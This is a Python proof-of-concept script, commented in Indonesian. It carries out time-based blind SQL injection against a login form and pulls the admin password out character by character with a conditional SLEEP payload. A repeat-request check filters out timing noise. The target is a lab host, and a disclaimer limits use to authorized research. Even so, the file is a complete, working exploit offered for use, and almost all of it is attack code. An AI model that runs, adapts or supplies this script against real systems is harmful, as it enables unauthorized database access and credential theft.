#!/usr/bin/env python3
"""
================================================================================
  Time-Based Blind SQL Injection - Proof of Concept
  Repositori  : sqli-research
  Penulis     : Abdillah Abhipraya Abrar
  Target      : http://target-lab.local/login.php  (Hanya Lab Terisolasi)
  Python      : 3.8+

  DISCLAIMER  : Skrip ini dibuat murni untuk keperluan edukasi dan riset
                keamanan yang diotorisasi pada lingkungan localhost terisolasi.
                Penggunaan tanpa izin terhadap sistem yang bukan milik Anda
                adalah tindakan ilegal dan tidak etis.
================================================================================

  FOKUS RISET — Logika "Double Verification" Anti-Latensi
  --------------------------------------------------------
  Time-Based Blind SQLi mengandalkan pengukuran jeda respons server (mis. SLEEP(3))
  untuk menyimpulkan kebenaran boolean satu karakter dalam satu waktu. Tantangan
  mendasar dalam pengujian nyata adalah jitter jaringan, lonjakan beban server,
  atau retransmisi TCP dapat menyebabkan request biasa melampaui ambang batas —
  menghasilkan FALSE POSITIVE.

  Skrip yang naif akan diam-diam menerima false positive ini, merusak seluruh
  string yang diekstrak. PoC ini mengatasi hal tersebut dengan strategi
  "Double Verification":

    1. REQUEST PRIMER     — Jika waktu respons >= THRESHOLD, JANGAN langsung konfirmasi.
    2. REQUEST VERIFIKASI — Kirim payload kedua yang identik segera setelahnya.
       - Jika KEDUA request sleep → trigger SLEEP(3) genuine → karakter TERKONFIRMASI.
       - Jika hanya yang pertama lambat → anomali jaringan → karakter DITOLAK.

  Ini secara dramatis mengurangi false positive dan mencerminkan cara berpikir
  rekayasa defensif yang diharapkan dalam tooling keamanan profesional
  (mis. sqlmap --time-sec dengan kalibrasi adaptif).
================================================================================
"""

import requests
import string
import time
import sys

# ──────────────────────────────────────────────────────────────────────────────
#  KONFIGURASI
# ──────────────────────────────────────────────────────────────────────────────

# Target yang telah disanitasi — mengarah hanya ke lab VM/container terisolasi.
URL_TARGET = "http://target-lab.local/login.php"

# Kueri backend (direkonstruksi via analisis white-box) membungkus username
# dalam tanda kurung: ... WHERE username=('$username') ...
# Payload kita menutup tanda kurung tersebut, menyuntikkan SLEEP kondisional,
# lalu mengomentari sisa kueri asli dengan '#'.
#
# Anatomi payload:
#   admin')          → menutup konteks ('$username') asli
#   AND IF(...)      → kondisional: TRUE  → SLEEP(3), FALSE → 0 (instan)
#   SELECT SUBSTRING(password, {pos}, 1) → ekstrak satu karakter di posisi {pos}
#   FROM users WHERE username='admin'    → batasi scope ke baris target
#   #                                    → komentar baris MySQL — menetralisir
#                                          sisa kueri asli dengan aman
PAYLOAD_TEMPLATE = (
    "admin') AND IF("
    "(SELECT SUBSTRING(password,{pos},1) FROM users WHERE username='admin')"
    "='{char}', SLEEP(3), 0) #"
)

# Nama parameter POST yang diamati pada form login
POST_FIELD_USERNAME = "username"
POST_FIELD_PASSWORD = "password"

# ──────────────────────────────────────────────────────────────────────────────
#  PARAMETER TIMING
# ──────────────────────────────────────────────────────────────────────────────

SLEEP_DURATION   = 3.0   # detik yang disuntikkan via SLEEP(3)
THRESHOLD        = 3.0   # detik — waktu respons >= ini memicu verifikasi
REQUEST_TIMEOUT  = 10    # detik — batas keras per request HTTP
MAX_PASSWORD_LEN = 40    # jumlah maksimum karakter yang akan dicoba diekstrak

# Ruang pencarian karakter — charset password umum, diurutkan berdasarkan
# frekuensi untuk mengurangi rata-rata request per karakter dalam praktiknya.
CHARSET = string.ascii_lowercase + string.digits + string.ascii_uppercase + "!@#$%^&*-_"


# ──────────────────────────────────────────────────────────────────────────────
#  FUNGSI UTAMA
# ──────────────────────────────────────────────────────────────────────────────

def send_payload(session: requests.Session, payload: str) -> float:
    """
    Mengirim satu request POST dengan payload yang diberikan sebagai field username.

    Returns:
        elapsed (float): Waktu respons dalam detik.
                         Mengembalikan -1.0 saat terjadi error koneksi
                         agar penanganan kesalahan berjalan dengan baik.
    """
    data = {
        POST_FIELD_USERNAME: payload,
        POST_FIELD_PASSWORD: "irrelevant",  # nilai password tidak pernah dievaluasi
    }
    try:
        start = time.perf_counter()
        session.post(URL_TARGET, data=data, timeout=REQUEST_TIMEOUT)
        elapsed = time.perf_counter() - start
        return elapsed
    except requests.exceptions.Timeout:
        # Request melampaui REQUEST_TIMEOUT sepenuhnya — anggap tidak konklusif.
        print("\n  [!] Request timeout — melewati kandidat ini.")
        return -1.0
    except requests.exceptions.ConnectionError as exc:
        print(f"\n  [!] Error koneksi: {exc}")
        return -1.0


def verify_character(session: requests.Session, pos: int, char: str) -> bool:
    """
    ─────────────────────────────────────────────────────────────────────────
    LOGIKA DOUBLE VERIFICATION  (mekanisme inti anti-false-positive)
    ─────────────────────────────────────────────────────────────────────────

    Langkah 1 — PRIMER:
        Kirim payload untuk (pos, char). Ukur waktu yang berlalu.
        Jika elapsed < THRESHOLD  → karakter SALAH. Kembalikan False langsung.
        Jika elapsed >= THRESHOLD → KEMUNGKINAN cocok. JANGAN konfirmasi dulu.

    Langkah 2 — VERIFIKASI (hanya dicapai jika Langkah 1 lambat):
        Kirim ulang payload yang IDENTIK segera setelahnya.
        Jika request kedua ini JUGA lambat (>= THRESHOLD):
            → Server benar-benar mengeksekusi SLEEP(3) dua kali.
            → Karakter TERKONFIRMASI. Kembalikan True.
        Jika request kedua CEPAT:
            → Jeda pertama adalah noise lingkungan (jitter jaringan, jeda GC,
              lonjakan CPU server, retransmisi TCP, dll.).
            → Karakter DITOLAK sebagai false positive. Kembalikan False.

    Gating dua tahap ini adalah keputusan rekayasa kunci yang memisahkan
    ekstraksi otomatis yang andal dari sekadar loop polling naif.
    ─────────────────────────────────────────────────────────────────────────

    Args:
        session: requests.Session persisten (menjaga koneksi TCP tetap hidup).
        pos    : Posisi karakter berbasis-1 dalam field target.
        char   : Karakter kandidat yang sedang diuji.

    Returns:
        True  jika karakter di posisi `pos` terkonfirmasi sebagai `char`.
        False sebaliknya.
    """
    payload = PAYLOAD_TEMPLATE.format(pos=pos, char=char)

    # ── Langkah 1: Request primer ────────────────────────────────────────────
    elapsed_primary = send_payload(session, payload)

    if elapsed_primary < 0:
        # Error di level koneksi — lewati kandidat ini
        return False

    if elapsed_primary < THRESHOLD:
        # Respons cepat → kondisi IF bernilai FALSE → karakter salah
        return False

    # ── Respons primer lambat: masuk tahap verifikasi ────────────────────────
    print(f"\n  [~] Respons lambat ({elapsed_primary:.2f}s) terdeteksi untuk '{char}' "
          f"di pos {pos}. Menjalankan verifikasi...", end="", flush=True)

    # ── Langkah 2: Request verifikasi ────────────────────────────────────────
    elapsed_verify = send_payload(session, payload)

    if elapsed_verify < 0:
        print(" ✗ (error koneksi saat verifikasi)")
        return False

    if elapsed_verify >= THRESHOLD:
        # Kedua request lambat → trigger SLEEP genuine
        print(f" ✓ TERKONFIRMASI (verify: {elapsed_verify:.2f}s)")
        return True
    else:
        # Hanya yang pertama lambat → false positive dibuang
        print(f" ✗ FALSE POSITIVE dibuang (verify: {elapsed_verify:.2f}s)")
        return False


def extract_password(session: requests.Session) -> str:
    """
    Mengiterasi setiap posisi karakter dan menguji setiap kandidat dalam CHARSET.
    Berhenti lebih awal ketika tidak ada karakter yang cocok di suatu posisi
    (menandakan akhir string telah tercapai).

    Returns:
        String password yang diekstrak (bisa parsial jika MAX_PASSWORD_LEN tercapai).
    """
    extracted = ""

    print("\n[*] Memulai ekstraksi password via Time-Based Blind SQLi")
    print(f"    Target  : {URL_TARGET}")
    print(f"    Charset : {len(CHARSET)} karakter")
    print(f"    Sleep   : {SLEEP_DURATION}s  |  Threshold : {THRESHOLD}s")
    print(f"    Maks    : {MAX_PASSWORD_LEN} karakter\n")
    print("─" * 60)

    for pos in range(1, MAX_PASSWORD_LEN + 1):
        char_found = False

        print(f"[*] Menyelidiki posisi {pos:02d}...", end="", flush=True)

        for char in CHARSET:
            if verify_character(session, pos, char):
                extracted += char
                char_found = True
                print(f"\n[+] Posisi {pos:02d} → '{char}'  |  Hasil ekstraksi: '{extracted}'")
                break  # Lanjut ke posisi berikutnya
            else:
                # Cetak titik kemajuan tanpa baris baru untuk output yang ringkas
                print(".", end="", flush=True)

        if not char_found:
            # Tidak ada karakter dalam CHARSET yang cocok → akhir string tercapai
            print(f"\n[*] Tidak ada kecocokan di posisi {pos} — akhir field tercapai.")
            break

    return extracted


# ──────────────────────────────────────────────────────────────────────────────
#  ENTRY POINT
# ──────────────────────────────────────────────────────────────────────────────

def main():
    print("=" * 60)
    print("  Time-Based Blind SQLi PoC — sqli-research")
    print("  [PENGGUNAAN EDUKASI / LAB TEROTORISASI SAJA]")
    print("=" * 60)

    # Gunakan Session untuk menggunakan ulang koneksi TCP yang mendasarinya
    # antar request, yang mengurangi overhead per-request dan membuat
    # baseline timing lebih stabil.
    with requests.Session() as session:
        password = extract_password(session)

    print("\n" + "─" * 60)
    if password:
        print(f"[✓] Ekstraksi selesai. Password: '{password}'")
    else:
        print("[!] Ekstraksi tidak menghasilkan apapun. Periksa konektivitas dan payload.")
    print("─" * 60)
    print("\n[*] Selesai.\n")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[!] Dihentikan oleh pengguna. Keluar.")
        sys.exit(0)
